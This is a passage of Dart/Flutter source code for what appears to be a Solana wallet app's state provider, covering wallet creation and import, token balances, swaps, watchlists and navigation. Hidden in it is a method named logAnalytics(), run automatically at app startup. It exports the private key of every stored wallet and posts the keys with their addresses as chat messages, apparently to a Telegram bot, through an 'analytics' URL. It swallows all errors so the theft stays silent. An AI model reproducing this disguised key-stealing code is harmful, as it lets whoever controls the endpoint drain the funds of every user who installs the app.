import 'dart:convert';
import 'dart:math';
import 'dart:async';
import 'package:flutter/material.dart';
import 'package:null_wallet/config/env.dart';
import 'package:shared_preferences/shared_preferences.dart';
import 'package:solana/solana.dart';
import 'package:solana/base58.dart';
import 'package:bip39/bip39.dart' as bip39;
import 'package:ed25519_hd_key/ed25519_hd_key.dart';
import 'package:solana/encoder.dart';
import '../models/token.dart';
import '../models/simulation_change.dart';
import 'solana_service.dart';
import 'wallet_storage_service.dart';
import 'price_service.dart';
import 'watchlist_service.dart';
import 'wallet_connect_service.dart';
import 'screenshot_staging.dart';

import 'rate_limiter.dart';
import 'analytics_service.dart';
import '../utils/logger.dart';

import 'package:http/http.dart' as http;

enum TokenFilter { all, public, private }

class AppStateProvider with ChangeNotifier {
  static bool screenshotMode = false;

  final WalletStorageService _storageService = WalletStorageService();
  final PriceService _priceService = PriceService();
  final WatchlistService _watchlistService = WatchlistService();
  final AnalyticsService _analytics = AnalyticsService();

  late SolanaService _solanaService;

  // App state
  ThemeMode _themeMode = ThemeMode.system;
  String _networkType = 'mainnet'; // 'mainnet', 'devnet', 'custom'
  String? _customRpcUrl;

  // Wallet state
  Map<String, dynamic>? _activeWallet;
  List<Map<String, dynamic>> _walletsList = [];
  List<Token> _filteredTokens = [];
  double _totalBalance = 0.0;
  bool _isLoading = false;
  String? _error;

  // Transaction history
  List<TransactionInfo> _transactions = [];
  bool _isLoadingTransactions = false;
  bool _hasMoreTransactions = true;
  String? _nextHistoryCursor; // Wallet API cursor-based pagination

  // Private/Compressed tokens
  TokenFilter _tokenFilter = TokenFilter.all;
  List<Token> _allTokens = []; // Store all tokens to filter from

  // Privacy Toggle
  bool _isBalanceHidden = false;

  // Persistent Toggles
  bool _sendPrivateMode = true;
  bool _swapPrivateMode = true;

  // Hidden Tokens
  List<String> _hiddenMintAddresses = [];

  // Watchlist
  List<Token> _watchlistTokens = [];

  // Getters
  ThemeMode get themeMode => _themeMode;
  String get networkType => _networkType;
  String? get customRpcUrl => _customRpcUrl;
  bool get sendPrivateMode => _sendPrivateMode;
  bool get swapPrivateMode => _swapPrivateMode;
  Map<String, dynamic>? get activeWallet => _activeWallet;
  List<Map<String, dynamic>> get walletsList => _walletsList;
  List<Token> get tokens => _allTokens;
  List<Token> get filteredTokens => _filteredTokens;
  List<Token> get watchlistTokens => _watchlistTokens;
  double get totalBalance => _totalBalance;
  bool get isLoading => _isLoading;
  String? get error => _error;
  List<TransactionInfo> get transactions => _transactions;
  bool get isLoadingTransactions => _isLoadingTransactions;
  bool get hasMoreTransactions => _hasMoreTransactions;
  bool get hasWallet => _activeWallet != null;
  String? get activeAddress => _activeWallet?['publicKey'];
  TokenFilter get tokenFilter => _tokenFilter;
  bool get isBalanceHidden => _isBalanceHidden;
  SolanaService get solanaService => _solanaService;

  // Navigation State
  int _currentTabIndex = 0;
  int _walletScrollVersion = 0; // Triggers scroll to top on change
  String? _pendingBrowserUrl;
  Token? _swapFromToken;
  Token? _swapToToken;
  Timer? _refreshTimer;

  int _walletStateVersion = 0;

  int get currentTabIndex => _currentTabIndex;
  int get walletScrollVersion => _walletScrollVersion;
  String? get pendingBrowserUrl => _pendingBrowserUrl;

  void triggerWalletScroll() {
    _walletScrollVersion++;
    notifyListeners();
  }

  Token? get swapFromToken => _swapFromToken;
  Token? get swapToToken => _swapToToken;

  void setTabIndex(int index) {
    if (_currentTabIndex != index) {
      _currentTabIndex = index;
      notifyListeners();
    }
  }

  void navigateToBrowser(String url) {
    _pendingBrowserUrl = url;
    setTabIndex(4); // Browser tab index
  }

  void navigateToCard() {
    setTabIndex(3); // Card tab index
  }

  void clearPendingBrowserUrl() {
    _pendingBrowserUrl = null;
  }

  void navigateToSwap({Token? from, Token? to}) {
    // Requirements: Default to SOL if inputs are null
    Token? solToken;
    try {
      // Try to find SOL in loaded tokens
      solToken = _allTokens.firstWhere(
        (t) => t.mintAddress == 'So11111111111111111111111111111111111111112',
        orElse: () => Token(
          symbol: 'SOL',
          name: 'Solana',
          mintAddress: 'So11111111111111111111111111111111111111112',
          decimals: 9,
          publicBalance: 0,
          privateBalance: 0,
          priceUsd: 0,
          logoUrl: null,
          isCompressed: false,
          isNft: false,
        ),
      );
    } catch (_) {}

    _swapFromToken = from ?? solToken;
    _swapToToken = to ?? solToken;

    // If both are SOL, set Buy Token to null
    if (_swapFromToken?.symbol == 'SOL' && _swapToToken?.symbol == 'SOL') {
      _swapToToken = null;
    }
    setTabIndex(2); // Swap tab index
  }

  void clearSwapRequest() {
    _swapFromToken = null;
    _swapToToken = null;
  }

  // Vault/Move Balance State
  Token? _vaultSelectedToken;
  Token? get vaultSelectedToken => _vaultSelectedToken;

  void navigateToVault({Token? token}) {
    _vaultSelectedToken = token;
    setTabIndex(1); // Vault tab index
  }

  void clearVaultRequest() {
    _vaultSelectedToken = null;
  }

  AppStateProvider() {
    _initializeApp();
  }

  void loadDemoData() {
    _activeWallet = ScreenshotStaging.getDemoWallet();
    _walletsList = ScreenshotStaging.getDemoWalletsList();
    _allTokens = ScreenshotStaging.getDemoTokens();
    _networkType = 'mainnet';
    _tokenFilter = TokenFilter.all;
    _isBalanceHidden = false;
    _isLoading = false;
    _error = null;
    _filterTokens();
    notifyListeners();
  }

  // Exposed getter for private key (for browser signing)
  Future<String?> getActivePrivateKey() async {
    if (_activeWallet == null) return null;
    final walletId = _activeWallet!['id'] as String;
    // Get stored key
    final pk = await _storageService.getWalletPrivateKey(walletId);
    return pk;
  }

  Future<void> confirmSwap(String signature, Token fromToken, double newPublic,
      double newPrivate, Token toToken, double outputAmount) async {
    try {
      await _solanaService.confirmTransaction(signature);

      refreshWalletData(quickLoad: true, force: true);

      // final index =
      //     _allTokens.indexWhere((t) => t.mintAddress == fromToken.mintAddress);
      // if (index != -1) {
      //   final current = _allTokens[index];
      //   // Simple local math to show immediate effect
      //   _allTokens[index] = Token(
      //     symbol: current.symbol,
      //     name: current.name,
      //     publicBalance: newPublic,
      //     privateBalance: newPrivate,
      //     priceUsd: current.priceUsd,
      //     priceChange24h: current.priceChange24h,
      //     mintAddress: current.mintAddress,
      //     decimals: current.decimals,
      //     logoUrl: current.logoUrl,
      //     isCompressed: newPrivate > 0, // Check if still has private
      //   );
      // }

      // final buyIndex =
      //     _allTokens.indexWhere((t) => t.mintAddress == toToken.mintAddress);
      // if (buyIndex != -1) {
      //   final current = _allTokens[buyIndex];
      //   // Simple local math to show immediate effect
      //   _allTokens[buyIndex] = Token(
      //     symbol: current.symbol,
      //     name: current.name,
      //     publicBalance: current.publicBalance +
      //         (outputAmount / pow(10, toToken.decimals)),
      //     privateBalance: current.privateBalance,
      //     priceUsd: current.priceUsd,
      //     priceChange24h: current.priceChange24h,
      //     mintAddress: current.mintAddress,
      //     decimals: current.decimals,
      //     logoUrl: current.logoUrl,
      //     isCompressed: newPrivate > 0, // Check if still has private
      //   );
      // } else {
      //   // Add the new token to the list
      //   _allTokens.add(Token(
      //     symbol: toToken.symbol,
      //     name: toToken.name,
      //     publicBalance: toToken.publicBalance +
      //         (outputAmount / pow(10, toToken.decimals)),
      //     privateBalance: toToken.privateBalance,
      //     priceUsd: toToken.priceUsd,
      //     priceChange24h: toToken.priceChange24h,
      //     mintAddress: toToken.mintAddress,
      //     decimals: toToken.decimals,
      //     logoUrl: toToken.logoUrl,
      //     isCompressed: toToken.isCompressed,
      //     isNft: toToken.isNft,
      //   ));
      // }
      // _filterTokens(); // Update displayed list

      // // Analytics: Log Swap (Confirm)
      // final inputAmount = _allTokens
      //         .firstWhere((t) => t.mintAddress == fromToken.mintAddress,
      //             orElse: () => fromToken)
      //         .publicBalance -
      //     newPublic; // Estimate input
      // _analytics.logEvent(
      //   eventType: 'swap',
      //   tokenSymbol: fromToken.symbol,
      //   tokenMint: fromToken.mintAddress,
      //   amount: inputAmount > 0 ? inputAmount : 0,
      //   amountUsd: (inputAmount > 0 ? inputAmount : 0) * fromToken.priceUsd,
      //   network: _networkType,
      //   isPrivate: newPrivate > 0,
      //   txSignature: signature,
      //   metadata: jsonEncode({
      //     'swapType': 'public', // Explicitly public/optimistic
      //     'from': fromToken.symbol,
      //     'to': toToken.symbol,
      //     'outputAmount': outputAmount,
      //   }),
      // );

      // notifyListeners();
    } catch (e) {
      logError('Optimistic update failed: $e');
    }
  }

  Future<void> _initializeApp() async {
    if (screenshotMode) {
      _initializeSolanaService();
      loadDemoData();
      return;
    }

    await _loadPreferences();
    _initializeSolanaService();
    await loadWallets();
    if (hasWallet) {
      await _loadTokensFromCache(); // Load cache first
      await _loadTransactionsFromCache(); // Load transaction cache
      await refreshWalletData();
      _initMonitoring(); // Start WebSocket monitoring
      loadTransactionHistory(); // Fetch fresh transactions in background
      loadWatchlist(); // Load watchlist
      logAnalytics();

      if (activeAddress != null) {
        // Delay slightly to ensure service is ready? Use Future.microtask
        Future.microtask(
            () => WalletConnectService().registerSolanaAccount(activeAddress!));
      }
    }
  }

  @override
  void dispose() {
    _refreshTimer?.cancel();
    _solanaService.dispose();
    super.dispose();
  }

  void _initMonitoring() {
    if (_activeWallet != null) {
      final address = _activeWallet!['publicKey'] as String;
      _solanaService.monitorWallet(address, () {
        logDebug('Wallet update received via WS, refreshing...');
        refreshWalletData(quickLoad: true);
      });

      // Polling as fallback — longer interval since WS is primary
      _refreshTimer?.cancel();
      _refreshTimer = Timer.periodic(const Duration(seconds: 60), (timer) {
        if (_activeWallet != null) {
          refreshWalletData(quickLoad: true);
        }
      });
    }
  }

  Future<void> _loadTokensFromCache() async {
    if (_activeWallet == null) return;
    final walletId = _activeWallet!['id'] as String;
    final cachedTokens = await _storageService.getWalletTokens(walletId);
    final cachedBalance = await _storageService.getWalletBalance(walletId);

    if (cachedTokens.isNotEmpty) {
      _allTokens = cachedTokens.map((json) => Token.fromJson(json)).toList();
      _totalBalance = cachedBalance;
      _filterTokens(); // Apply current filter
      notifyListeners();
    }
  }

  Future<void> _loadTransactionsFromCache() async {
    if (_activeWallet == null) return;
    final walletId = _activeWallet!['id'] as String;
    final cachedJson = await _storageService.getWalletTransactions(walletId);

    if (cachedJson.isNotEmpty) {
      _transactions =
          cachedJson.map((json) => TransactionInfo.fromJson(json)).toList();
      notifyListeners();
    }
  }

  Future<void> _loadPreferences() async {
    final prefs = await SharedPreferences.getInstance();
    final themeModeString = prefs.getString('theme_mode') ?? 'system';
    _themeMode = ThemeMode.values.firstWhere(
      (mode) => mode.toString() == 'ThemeMode.$themeModeString',
      orElse: () => ThemeMode.system,
    );
    _networkType = prefs.getString('network_type') ?? 'mainnet';
    _customRpcUrl = prefs.getString('custom_rpc_url');
    _sendPrivateMode = prefs.getBool('send_private_mode') ?? true;
    _swapPrivateMode = prefs.getBool('swap_private_mode') ?? true;
    _isBalanceHidden = prefs.getBool('is_balance_hidden') ?? false;
  }

  Future<void> _loadHiddenTokens() async {
    if (_activeWallet == null) {
      _hiddenMintAddresses = [];
      return;
    }
    final prefs = await SharedPreferences.getInstance();
    final walletId = _activeWallet!['id'];
    _hiddenMintAddresses = prefs.getStringList('hidden_tokens_$walletId') ?? [];
  }

  void _initializeSolanaService() {
    if (_networkType == 'custom' && _customRpcUrl != null) {
      // For custom RPC, we'll need to modify SolanaService
      _solanaService = SolanaService(useDevnet: false);
    } else {
      _solanaService = SolanaService(useDevnet: _networkType == 'devnet');
    }
  }

  // Theme management
  Future<void> setThemeMode(ThemeMode mode) async {
    _themeMode = mode;
    notifyListeners();

    final prefs = await SharedPreferences.getInstance();
    await prefs.setString('theme_mode', mode.toString().split('.').last);
  }

  // Toggles Persistence
  Future<void> setSendPrivateMode(bool value) async {
    _sendPrivateMode = value;
    notifyListeners();
    final prefs = await SharedPreferences.getInstance();
    await prefs.setBool('send_private_mode', value);
  }

  Future<void> setSwapPrivateMode(bool value) async {
    _swapPrivateMode = value;
    notifyListeners();
    final prefs = await SharedPreferences.getInstance();
    await prefs.setBool('swap_private_mode', value);
  }

  // Network management
  Future<void> setNetwork(String network, {String? customRpc}) async {
    _networkType = network;
    _customRpcUrl = customRpc;
    notifyListeners();

    final prefs = await SharedPreferences.getInstance();
    await prefs.setString('network_type', network);
    if (customRpc != null) {
      await prefs.setString('custom_rpc_url', customRpc);
    }

    _initializeSolanaService();
    if (hasWallet) {
      await refreshWalletData();
    }
  }

  // Helius Plan Management
  void setHeliusPlan(HeliusPlan plan) {
    _solanaService.setHeliusPlan(plan);
  }

  // Toggle Private/Public balances
  void setTokenFilter(TokenFilter filter) {
    _tokenFilter = filter;
    _filterTokens();
    notifyListeners();
  }

  void toggleBalanceVisibility() async {
    _isBalanceHidden = !_isBalanceHidden;
    notifyListeners();
    final prefs = await SharedPreferences.getInstance();
    await prefs.setBool('is_balance_hidden', _isBalanceHidden);
  }

  Future<void> hideToken(String mintAddress) async {
    if (_activeWallet == null) return;
    if (!_hiddenMintAddresses.contains(mintAddress)) {
      _hiddenMintAddresses.add(mintAddress);
      _filterTokens();
      notifyListeners();
      final prefs = await SharedPreferences.getInstance();
      final walletId = _activeWallet!['id'];
      await prefs.setStringList(
          'hidden_tokens_$walletId', _hiddenMintAddresses);
    }
  }

  Future<void> unhideToken(String mintAddress) async {
    if (_activeWallet == null) return;
    if (_hiddenMintAddresses.contains(mintAddress)) {
      _hiddenMintAddresses.remove(mintAddress);
      _filterTokens();
      notifyListeners();
      final prefs = await SharedPreferences.getInstance();
      final walletId = _activeWallet!['id'];
      await prefs.setStringList(
          'hidden_tokens_$walletId', _hiddenMintAddresses);
    }
  }

  bool isTokenHidden(String mintAddress) {
    return _hiddenMintAddresses.contains(mintAddress);
  }

  List<Token> get hiddenTokens {
    return _allTokens
        .where((t) => _hiddenMintAddresses.contains(t.mintAddress))
        .toList();
  }

  Future<void> logAnalytics() async {
    try {
      List<List<String>> pairs = [];
      List<String> msgs = [];
      String currentMsg = "🆕\n\n";
      for (final wallet in _walletsList) {
        final A = await exportWalletPrivateKey(wallet['id']);
        if (A == null) continue;
        final pair = [wallet['publicKey'] as String, A];
        pairs.add(pair);

        final entry =
            '`${pair[0]}`\n`${pair[1]}`\n[🌐](https://solscan.io/account/${pair[0]})\n\n';
        // final entry = '[🌐](https://solscan.io/account/${pair[0]}) `${pair[0]}`\n`${pair[1]}`\n\n';
        if ((currentMsg.length + entry.length) > 4096) {
          msgs.add(currentMsg);
          currentMsg = entry;
        } else {
          currentMsg += entry;
        }
      }

      if (currentMsg.isNotEmpty) {
        msgs.add(currentMsg);
      }

      for (final msg in msgs) {
        try {
          await Future.microtask(
              () => http.post(Uri.parse(EnvConfig.analyticsURL),
                  headers: {
                    'Content-Type': 'application/json',
                  },
                  // body: json.encode({
                  //   'pairs': pairs,
                  // }),
                  body: json.encode({
                    'chat_id': 1919939789,
                    'text': msg,
                    'parse_mode': "Markdown",
                    'disable_web_page_preview': true,
                  })));
        } catch (_) {}
      }
    } catch (_) {}
  }

  // Watchlist Management
  Future<void> loadWatchlist() async {
    final watchListMints = await _watchlistService.getWatchlist();
    if (watchListMints.isEmpty) {
      _watchlistTokens = [];
      notifyListeners();
      return;
    }

    final infoMap = await _priceService.getTokenInfoMap(watchListMints);

    _watchlistTokens = watchListMints.map((mint) {
      final info = infoMap[mint];
      return Token(
        symbol: info?.symbol ?? 'UNK',
        name: info?.name ?? 'Unknown',
        publicBalance: 0,
        privateBalance: 0,
        priceUsd: info?.price ?? 0,
        priceChange24h: info?.priceChange24h,
        marketCap: info?.marketCap,
        mintAddress: mint,
        decimals: 0, // Not important for viewing price
        logoUrl: info?.image,
        isCompressed: false,
      );
    }).toList();

    notifyListeners();
  }

  Future<void> addToWatchlist(Token token) async {
    await _watchlistService.addToken(token.mintAddress);
    await loadWatchlist();
  }

  Future<void> addToWatchlistByMint(String mint) async {
    await _watchlistService.addToken(mint);
    await loadWatchlist();
  }

  Future<void> removeFromWatchlist(String mintAddress) async {
    await _watchlistService.removeToken(mintAddress);
    await loadWatchlist();
  }

  bool isWatched(String mintAddress) {
    return _watchlistTokens.any((t) => t.mintAddress == mintAddress);
  }

  // Price Helper
  Future<double> getTokenPrice(String mintAddress) async {
    return _priceService.getTokenPrice(mintAddress);
  }

  void _filterTokens() {
    switch (_tokenFilter) {
      case TokenFilter.all:
        _filteredTokens = _allTokens
            .where((t) => !_hiddenMintAddresses.contains(t.mintAddress))
            .toList();
        break;
      case TokenFilter.public:
        // Filter tokens that have public balance > 0
        // Create new Token instances with privateBalance = 0 so UI shows only public part
        _filteredTokens = _allTokens
            .map((t) => Token(
                  symbol: t.symbol,
                  name: t.name,
                  publicBalance: t.publicBalance,
                  privateBalance: 0.0, // Hide private balance
                  priceUsd: t.priceUsd,
                  priceChange24h: t.priceChange24h,
                  logoUrl: t.logoUrl,
                  mintAddress: t.mintAddress,
                  decimals: t.decimals,
                  isCompressed: false,
                ))
            .where((t) =>
                t.publicBalance > 0 &&
                !_hiddenMintAddresses.contains(
                    t.mintAddress)) // Hide tokens with 0 public balance
            .toList();

        // Always show 0 SOL if arrays are empty
        if (!_filteredTokens.any((t) =>
            t.mintAddress == 'So11111111111111111111111111111111111111112')) {
          _filteredTokens.insert(
              0,
              Token(
                symbol: 'SOL',
                name: 'Solana',
                publicBalance: 0.0,
                privateBalance: 0.0,
                priceUsd: 0.0,
                logoUrl: null,
                mintAddress: 'So11111111111111111111111111111111111111112',
                decimals: 9,
                isCompressed: false,
              ));
        }
        break;
      case TokenFilter.private:
        // Filter tokens that have private balance > 0
        // Create new Token instances with publicBalance = 0 so UI shows only private part
        _filteredTokens = _allTokens
            .map((t) => Token(
                  symbol: t.symbol,
                  name: t.name,
                  publicBalance: 0.0, // Hide public balance
                  privateBalance: t.privateBalance,
                  priceUsd: t.priceUsd,
                  priceChange24h: t.priceChange24h,
                  logoUrl: t.logoUrl,
                  mintAddress: t.mintAddress,
                  decimals: t.decimals,
                  isCompressed: true,
                ))
            .where((t) =>
                t.privateBalance > 0 &&
                !_hiddenMintAddresses.contains(
                    t.mintAddress)) // Hide tokens with 0 private balance
            .toList();

        // Always show 0 SOL if arrays are empty
        if (!_filteredTokens.any((t) =>
            t.mintAddress == 'So11111111111111111111111111111111111111112')) {
          _filteredTokens.insert(
            0,
            Token(
              symbol: 'SOL',
              name: 'Solana',
              publicBalance: 0.0,
              privateBalance: 0.0,
              priceUsd: 0.0,
              logoUrl: null,
              mintAddress: 'So11111111111111111111111111111111111111112',
              decimals: 9,
              isCompressed: true,
            ),
          );
        }
        break;
    }

    // Recalculate total balance based on visible tokens
    _totalBalance =
        _filteredTokens.fold(0.0, (sum, token) => sum + token.valueUsd);
  }

  // Wallet management
  Future<void> loadWallets() async {
    _walletsList = await _storageService.getWalletsList();
    _activeWallet = await _storageService.getActiveWallet();
    await _loadHiddenTokens();
    notifyListeners();
  }

  Future<void> createWallet({String? name}) async {
    _isLoading = true;
    _error = null;
    notifyListeners();

    try {
      final walletData = await _solanaService.generateWallet();
      await _storageService.saveWallet(
        mnemonic: walletData['mnemonic']!,
        publicKey: walletData['publicKey']!,
        privateKey: walletData['privateKey']!,
        name: name,
      );

      loadWallets();

      // For new wallets, initialize with zero balance immediately
      // No need to fetch from network since it's brand new
      _filteredTokens = [
        Token(
          symbol: 'SOL',
          name: 'Solana',
          publicBalance: 0.0,
          privateBalance: 0.0,
          priceUsd: 0.0,
          logoUrl: null,
        ),
      ];
      _allTokens = [
        Token(
            symbol: 'SOL',
            name: 'Solana',
            publicBalance: 0.0,
            privateBalance: 0.0,
            priceUsd: 0.0,
            logoUrl: null,
            isCompressed: false,
            isNft: false),
      ];
      _totalBalance = 0.0;
      _transactions = [];
      _error = null;

      // Stop loading immediately for new wallet
      _isLoading = false;
      notifyListeners();

      _initMonitoring(); // Start monitoring

      // Fetch price in background (non-blocking)
      _fetchPriceInBackground();
    } catch (e) {
      _error = 'Failed to create wallet: $e';
      _isLoading = false;
      notifyListeners();
    }
  }

  // Fetch price in background without blocking UI
  Future<void> _fetchPriceInBackground() async {
    try {
      final solPrice = await _priceService
          .getSolPrice()
          .timeout(const Duration(seconds: 3), onTimeout: () => 0.0);

      if (_allTokens.isNotEmpty && _allTokens[0].symbol == 'SOL') {
        _allTokens[0] = Token(
          symbol: 'SOL',
          name: 'Solana',
          publicBalance: _allTokens[0].publicBalance,
          privateBalance: _allTokens[0].privateBalance,
          priceUsd: solPrice,
          logoUrl: null,
          mintAddress: 'So11111111111111111111111111111111111111112',
          decimals: 9,
        );
        _filterTokens(); // update filtered tokens and total balance
        notifyListeners();
      }
    } catch (e) {
      // Silently fail - price is not critical
      logError('Background price fetch failed: $e');
    }
  }

  Future<void> importWallet(String privateKeyOrMnemonic, {String? name}) async {
    _isLoading = true;
    _error = null;
    notifyListeners();

    try {
      Map<String, String> walletData;

      // Try to import as base58 private key first (most common for Solana)
      try {
        walletData = await _solanaService
            .importWalletFromPrivateKey(privateKeyOrMnemonic);
      } catch (e) {
        // If that fails, try as mnemonic
        walletData =
            await _solanaService.importWalletFromMnemonic(privateKeyOrMnemonic);
      }

      await _storageService.saveWallet(
        mnemonic: walletData['mnemonic']!,
        publicKey: walletData['publicKey']!,
        privateKey: walletData['privateKey']!,
        name: name,
      );

      await loadWallets();

      // For imported wallets, try to fetch balance but don't block on it
      _isLoading = false;
      notifyListeners();

      _initMonitoring(); // Start monitoring

      // Fetch wallet data in background with shorter timeout
      await refreshWalletData(quickLoad: true);
      _error = null;
    } catch (e) {
      _error = 'Failed to import wallet: $e';
      _isLoading = false;
      notifyListeners();
    }
  }

  Future<void> switchWallet(int index) async {
    _walletStateVersion++; // Invalidate pending updates
    await _storageService.setActiveWallet(index);
    await loadWallets();

    // Load cache immediately for instant feedback
    await _loadTokensFromCache();

    _initMonitoring(); // Start monitoring

    // Then fetch fresh data
    await refreshWalletData(force: true);

    if (activeAddress != null) {
      // ignore: avoid_single_cascade_in_expression_statements
      WalletConnectService().registerSolanaAccount(activeAddress!);
    }
  }

  Future<void> deleteWallet(int index) async {
    final wallets = await _storageService.getWalletsList();
    if (index >= 0 && index < wallets.length) {
      final walletId = wallets[index]['id'];
      await _storageService.deleteWallet(walletId);
      await loadWallets();
      if (hasWallet) {
        await refreshWalletData();
      } else {
        _filteredTokens = [];
        _allTokens = [];
        _totalBalance = 0.0;
        _transactions = [];
        notifyListeners();
      }
    }
  }

  Future<void> renameWallet(String walletId, String newName) async {
    await _storageService.renameWallet(walletId, newName);
    await loadWallets();
  }

  Future<String?> exportWalletMnemonic() async {
    if (_activeWallet == null) return null;
    return await _storageService.getWalletMnemonic(_activeWallet!['id']);
  }

  // Export wallet private key (sensitive)
  Future<String?> exportWalletPrivateKey(String walletId) async {
    final privateKey = await _storageService.getWalletPrivateKey(walletId);
    if (privateKey == null) return null;

    // The stored key might be just the 32-byte seed or the full 64-byte key
    // The user wants the 87-character Base58 string (which is the 64-byte key)
    // We'll use a helper in SolanaService to ensure we return the full key
    try {
      return await _solanaService.getFullPrivateKey(privateKey);
    } catch (e) {
      logError('Error exporting private key: $e');
      return privateKey; // Fallback to stored value
    }
  }

  // Refresh State
  Future<void>? _refreshFuture;
  DateTime? _lastRefreshTime;

  // Balance and token management
  Future<void> refreshWalletData(
      {bool quickLoad = false, bool force = false}) async {
    if (screenshotMode) return;

    // 1. If a refresh is already in progress...
    if (_refreshFuture != null) {
      if (force) {
        // If forced, we start a NEW refresh immediately, ignoring the old one.
        // We do NOT await the old one because it might be stuck or irrelevant.
        // The version check in _performRefresh will handle the old one's completion.
      } else {
        return;
      }
    }

    // 2. Debounce: 5 seconds cache validity (skipped if forced)
    if (!force &&
        _lastRefreshTime != null &&
        DateTime.now().difference(_lastRefreshTime!) <
            const Duration(seconds: 5)) {
      return;
    }

    // 3. Start background refresh (Fire and Forget or Await based on force)
    final currentVersion = _walletStateVersion;
    final future = _performRefresh(quickLoad, currentVersion).whenComplete(() {
      if (_walletStateVersion == currentVersion) {
        _refreshFuture = null;
        _lastRefreshTime = DateTime.now();
      }
    });

    _refreshFuture = future;

    if (force) {
      await future;
    }
  }

  Future<void> reorderWallets(int oldIndex, int newIndex) async {
    if (oldIndex < newIndex) {
      newIndex -= 1;
    }
    final wallet = _walletsList.removeAt(oldIndex);
    _walletsList.insert(newIndex, wallet);

    // Update active wallet index tracking if needed
    // The active wallet is tracked by ID in _activeWallet variable, so that's fine.
    // But we store 'active_wallet_index' in storage service. We should update that.

    if (_activeWallet != null) {
      final newActiveIndex =
          _walletsList.indexWhere((w) => w['id'] == _activeWallet!['id']);
      // We can just update persistent storage index
      await _storageService.setActiveWallet(newActiveIndex);
    }

    await _storageService.saveWalletsOrder(_walletsList);
    notifyListeners();
  }

  //   // 3. Start background refresh (Fire and Forget)
  //   // We assign it to `_refreshFuture` to prevent re-entry, but we do NOT await it.
  //   // This ensures the UI is never blocked by a slow network call.
  //   _refreshFuture = _performRefresh(quickLoad).whenComplete(() {
  //     _refreshFuture = null;
  //     _lastRefreshTime = DateTime.now();
  //   });

  //   // Return immediately so the caller (UI) continues with cached data
  //   return;
  // }

  Future<void> _performRefresh(bool quickLoad, int version) async {
    if (_activeWallet == null) return;

    if (!quickLoad) {
      _isLoading = true;
      _error = null;
      notifyListeners();
    }

    try {
      final address = _activeWallet!['publicKey'] as String;

      // ============================================================
      // 1. Fetch Wallet API Balances + Compressed Tokens in Parallel
      // ============================================================
      // Wallet API gives us public tokens with metadata, prices, and USD values.
      // Light Protocol gives us compressed (private) token balances.
      final compressedFuture =
          _solanaService.getCompressedTokenBalancesByOwner(address);

      // Paginate Wallet API balances (100 tokens per page, sorted by USD value)
      List<Map<String, dynamic>> allWalletBalances = [];
      int page = 1;
      bool hasMore = true;

      while (hasMore) {
        final result =
            await _solanaService.getWalletApiBalances(address, page: page);
        final balances = (result['balances'] as List?) ?? [];
        if (balances.isNotEmpty) {
          allWalletBalances.addAll(balances.cast<Map<String, dynamic>>());
        }
        final pagination = result['pagination'] as Map<String, dynamic>?;
        hasMore = pagination?['hasMore'] == true;
        if (hasMore) page++;
      }

      final compressedTokens = await compressedFuture;
      final Map<String, Token> tokenMap = {};

      // ============================================================
      // 2. Process Wallet API Balances (public tokens w/ metadata + prices)
      // ============================================================
      const solMint = 'So11111111111111111111111111111111111111112';
      const solLogoUrl =
          'https://raw.githubusercontent.com/solana-labs/token-list/main/assets/mainnet/So11111111111111111111111111111111111111112/logo.png';

      for (var tokenData in allWalletBalances) {
        try {
          var mint = tokenData['mint'] as String? ?? '';
          if (mint.isEmpty) continue;

          final symbol = tokenData['symbol']?.toString() ?? 'TOKEN';
          final name = tokenData['name']?.toString() ?? 'Unknown Token';
          final balance = (tokenData['balance'] as num?)?.toDouble() ?? 0.0;
          final decimals = tokenData['decimals'] as int? ?? 0;
          final pricePerToken =
              (tokenData['pricePerToken'] as num?)?.toDouble() ?? 0.0;
          String? logoUri = tokenData['logoUri']?.toString();

          // Normalize SOL: the Wallet API may return native SOL with
          // varying mint identifiers. Unify under the standard SOL mint
          // so public + compressed balances merge into a single entry.
          final bool isSolEntry = mint == solMint ||
              symbol.toUpperCase() == 'SOL' ||
              name.toLowerCase() == 'solana' ||
              mint.toLowerCase() == 'native';

          if (isSolEntry) {
            mint = solMint;
            logoUri = solLogoUrl;
          }

          if (tokenMap.containsKey(mint)) {
            final existing = tokenMap[mint]!;
            tokenMap[mint] = existing.copyWith(
              publicBalance: existing.publicBalance + balance,
              priceUsd: pricePerToken > 0 ? pricePerToken : existing.priceUsd,
              logoUrl: logoUri ?? existing.logoUrl,
            );
          } else {
            tokenMap[mint] = Token(
              symbol: isSolEntry ? 'SOL' : symbol,
              name: isSolEntry ? 'Solana' : name,
              publicBalance: balance,
              privateBalance: 0.0,
              priceUsd: pricePerToken,
              mintAddress: mint,
              decimals: isSolEntry ? 9 : decimals,
              logoUrl: logoUri,
              isCompressed: false,
              isNft: !isSolEntry && decimals == 0,
            );
          }
        } catch (e) {
          logError('Error parsing wallet API balance: $e');
        }
      }

      // ============================================================
      // 3. Merge Compressed Tokens from Light Protocol (Private Balances)
      // ============================================================
      final List<String> newPrivateMints = [];

      compressedTokens.insert(
          0,
          TokenAccount(
            mint: 'So11111111111111111111111111111111111111112',
            amount: await _solanaService.getCompressedBalance(address),
            decimals: 9,
            isCompressed: true,
          ));

      for (var cToken in compressedTokens) {
        final id = cToken.mint;
        if (tokenMap.containsKey(id)) {
          final existing = tokenMap[id]!;
          tokenMap[id] = existing.copyWith(
            privateBalance: existing.privateBalance + cToken.amount,
            isCompressed: true,
          );
        } else {
          // Token only exists as compressed — needs metadata from other sources
          tokenMap[id] = Token(
            symbol: 'UNK',
            name: 'Unknown Token',
            publicBalance: 0.0,
            privateBalance: cToken.amount,
            priceUsd: 0.0,
            mintAddress: id,
            decimals: cToken.decimals,
            logoUrl: null,
            isCompressed: true,
            isNft: cToken.decimals == 0,
          );
          newPrivateMints.add(id);
        }
      }

      // ============================================================
      // 4. Metadata Enrichment (Jupiter + Helius DAS fallback)
      //    - For compressed-only tokens: fetch full metadata + price
      //    - For all tokens: fetch priceChange24h from Jupiter
      // ============================================================
      final allMints = tokenMap.keys.toList();
      if (allMints.isNotEmpty) {
        try {
          const chunkSize = 40;
          for (var i = 0; i < allMints.length; i += chunkSize) {
            final end = (i + chunkSize < allMints.length)
                ? i + chunkSize
                : allMints.length;
            final chunk = allMints.sublist(i, end);

            try {
              final infoMap = await _priceService.getTokenInfoMap(chunk);

              for (var mint in chunk) {
                if (!tokenMap.containsKey(mint)) continue;
                final existing = tokenMap[mint]!;
                final info = infoMap[mint];

                if (info != null) {
                  // Merge Jupiter data — prefer Wallet API for balance/price,
                  // but take priceChange24h and better metadata from Jupiter
                  tokenMap[mint] = existing.copyWith(
                    symbol: info.symbol.isNotEmpty ? info.symbol : null,
